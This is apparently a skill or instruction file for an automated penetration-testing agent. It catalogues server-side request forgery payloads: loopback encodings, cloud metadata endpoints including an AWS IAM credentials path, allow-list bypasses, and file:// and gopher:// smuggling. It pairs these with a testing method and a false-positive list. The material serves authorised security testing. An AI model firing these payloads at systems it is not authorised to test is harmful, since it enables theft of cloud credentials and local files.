---
name: ssrf-payloads
description: Concrete SSRF payloads - loopback/metadata addressing, encodings, DNS-rebind and redirect tricks, protocol smuggling - anchored to the ssrf oracle and its canary
---

# SSRF — Payload Arsenal

Confirm with the `ssrf` oracle: it proves the server itself fetched a URL you control by comparing a
response for a reachable internal/canary target against a control for one that cannot exist — a difference
the server's own fetch explains and the baseline does not. Prefer a canary you can observe over blind
guessing at internal services.

## Key Vulnerabilities

### Loopback and internal addressing (when no OAST is available)
- `http://127.0.0.1:PORT/` , `http://localhost:PORT/` , `http://[::1]:PORT/`
- Decimal/octal/hex IP: `http://2130706433/` , `http://0177.0.0.1/` , `http://0x7f.0.0.1/`
- Rare-but-valid loopbacks: `http://127.1/` , `http://0/` , `http://127.0.0.1.nip.io/`

### Cloud metadata (high value if the target runs in a cloud)
- AWS: `http://169.254.169.254/latest/meta-data/` and `/latest/meta-data/iam/security-credentials/`
- GCP: `http://metadata.google.internal/computeMetadata/v1/` (needs `Metadata-Flavor: Google`)
- Azure: `http://169.254.169.254/metadata/instance?api-version=2021-02-01` (needs `Metadata: true`)

### Filter / allow-list bypass
- Credential prefix: `http://expected-host@127.0.0.1/` ; `http://127.0.0.1#expected-host/`
- DNS rebind / wildcard DNS: `http://127.0.0.1.nip.io/` , `http://localtest.me/`
- Redirect pivot: point the input at a URL YOU control that 302-redirects to the internal target (defeats a
  front-door allow-list that only checks the first hop)
- Parser differential: `http://expected-host\\@127.0.0.1/` , extra slashes `http:///127.0.0.1/`

### Protocol smuggling (where the fetcher allows non-HTTP schemes)
- `file:///etc/passwd` (local file read via the fetcher) — confirm with the `path_traversal` oracle instead
- `gopher://127.0.0.1:6379/_` to speak to Redis/line protocols; `dict://`, `ftp://` where supported

## Testing Methodology

1. Find every parameter that names a URL/host/path, including indirect ones (webhook, avatar-by-URL, PDF-
   from-URL, import-from-URL, `Referer`-driven fetches).
2. Send a canary the oracle can distinguish (a reachable internal path vs a `*.invalid` control) through
   `run_oracle` → `ssrf`. Confirmation = the internal/canary fetch differs from the impossible control,
   repeatably. A uniform error for both is NOT a finding.
3. Blocked? Re-encode the SAME target (decimal IP, credential prefix, rebind host, redirect pivot) — the
   weakness is still SSRF; the encoding only gets the identical request past the filter.
4. Escalate to metadata or `file://`/`gopher://` only after the oracle confirms the server fetches your URL.

## Validation

The `ssrf` oracle confirms when a fetch of an internal/canary target differs, repeatably, from a control naming a host that cannot exist — a difference only the server's own outbound request explains.

## False Positives

- A uniform error/timeout for BOTH the internal target and the impossible control is not SSRF; the server may not be fetching at all.
- A client-side redirect or a link the app merely DISPLAYS (does not fetch) is not SSRF.
- A fetch that resolves but is sandboxed to an allow-listed CDN, with no internal reach, is not exploitable — do not report the mere presence of a URL parameter.
